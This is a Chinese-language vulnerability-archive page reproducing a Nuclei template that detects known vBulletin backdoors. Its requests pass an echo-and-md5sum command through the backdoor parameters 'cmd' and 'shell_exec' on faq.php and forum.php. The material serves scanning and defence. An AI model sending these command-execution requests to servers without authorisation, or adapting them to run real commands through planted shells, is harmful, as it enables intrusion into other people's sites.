---
title: 'vbulletin-backdoor: vBulletin Backdoor - Detect'
cve: ''
severity: 高危
type: ''
vendor: vbulletin
product: vBulletin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vbulletin/vbulletin-backdoor.yaml
biupoc_url: https://poc.biu.life/ti/upGIVkVdo4Fxa-o1SRTEA4j9ZTamZHAPxFHL8eS64QoIuVRD7uqhb6Z-S6ngHIIJkbmkBSVQhum38Lku
references:
- https://blog.sucuri.net/2017/01/vbulletin-malware-hackers-compete-backdoor-control.html
- https://www.darkreading.com/vulnerabilities-threats/mass-exploitation-of-vbulletin-flaw-raises-alarm
- https://firecompass.com/zero-auth-full-control-inside-the-critical-vbulletin-cve-2025-48827/
- https://medium.com/@id16899/7f374e7562d3
- https://krebsonsecurity.com/2013/10/thousands-of-sites-hacked-via-vbulletin-hole/
- https://gbhackers.com/active-exploits-detected-targeting-critical-vbulletin-vulnerability/
- https://www.bleepingcomputer.com/news/security/hackers-are-exploiting-critical-flaw-in-vbulletin-forum-software/
- https://securityaffairs.com/178481/security/two-flaws-in-vbulletin-forum-software-are-under-attack.html
- https://forum.vbulletin.com/forum/vbulletin-legacy-versions-products/legacy-vbulletin-versions/vbulletin-3-5-how-do-i-questions-and-troubleshooting/178159-is-this-a-trojan-or-backdoor-in-my-images-attachments-folder
- https://blog.kevintel.com/vbulletin-replaceadtemplate-kev/
---

# vbulletin-backdoor: vBulletin Backdoor - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/upGIVkVdo4Fxa-o1SRTEA4j9ZTamZHAPxFHL8eS64QoIuVRD7uqhb6Z-S6ngHIIJkbmkBSVQhum38Lku) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：vBulletin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: vbulletin-backdoor

info:
  name: vBulletin Backdoor - Detect
  author: MaStErCho
  severity: high
  reference:
    - https://github.com/OWASP/vbscan
    - https://blog.sucuri.net/2017/01/vbulletin-malware-hackers-compete-backdoor-control.html
  classification:
    cwe-id: CWE-78
  metadata:
    max-request: 21
  tags: backdoor,php,vbulletin,rce,vuln

flow: http(1) && http(2)

variables:
  num: "999999999"

http:
  - method: GET
    path:
      - '{{BaseURL}}'

    matchers:
      - type: word
        part: body
        words:
          - "content=\"vBulletin"
          - "id=\"vbulletin_css"
          - "clientscript/vbulletin"
          - "vBulletin_init"
        condition: or
        internal: true

  - method: GET
    path:
      - '{{BaseURL}}/faq.php?cmd=echo%20-n%20{{num}}|md5sum'
      - '{{BaseURL}}/forum.php?x=shell_exec&y=echo%20-n%20{{num}}|md5sum'
      - '{{BaseURL}}/{{paths}}/faq.php?cmd=echo%20-n%20{{num}}|md5sum'
      - '{{BaseURL}}/{{paths}}/forum.php?x=shell_exec&y=echo%20-n%20{{num}}|md5sum'

    payloads:
      paths:
        - 'boards'
        - 'board'
        - 'forum'
        - 'forums'
        - 'vb'

    stop-at-first-match: true
    host-redirects: true
    max-redirects: 3
    matchers:
      - type: dsl
        dsl:
          - "contains(body, '{{md5(num)}}')"
          - "status_code == 200"
        condition: and
# digest: 4a0a0047304502210081d30ca62ebadd13ddcc3211df58100e30151ecf11316b3b55ec08d0f990e4140220307df182652d100e6f09c9c10b4266fe7c4099c21a65e615ccc54e8e89e6ee1b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vbulletin-backdoor-vbulletin-backdoor-detect.yaml`](../../pocs/2025/2025_vbulletin-backdoor-vbulletin-backdoor-detect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vbulletin/vbulletin-backdoor.yaml
- https://blog.sucuri.net/2017/01/vbulletin-malware-hackers-compete-backdoor-control.html
- https://www.darkreading.com/vulnerabilities-threats/mass-exploitation-of-vbulletin-flaw-raises-alarm
- https://firecompass.com/zero-auth-full-control-inside-the-critical-vbulletin-cve-2025-48827/
- https://medium.com/@id16899/7f374e7562d3
- https://krebsonsecurity.com/2013/10/thousands-of-sites-hacked-via-vbulletin-hole/
- https://gbhackers.com/active-exploits-detected-targeting-critical-vbulletin-vulnerability/
- https://www.bleepingcomputer.com/news/security/hackers-are-exploiting-critical-flaw-in-vbulletin-forum-software/
- https://securityaffairs.com/178481/security/two-flaws-in-vbulletin-forum-software-are-under-attack.html
- https://forum.vbulletin.com/forum/vbulletin-legacy-versions-products/legacy-vbulletin-versions/vbulletin-3-5-how-do-i-questions-and-troubleshooting/178159-is-this-a-trojan-or-backdoor-in-my-images-attachments-folder
- https://blog.kevintel.com/vbulletin-replaceadtemplate-kev/
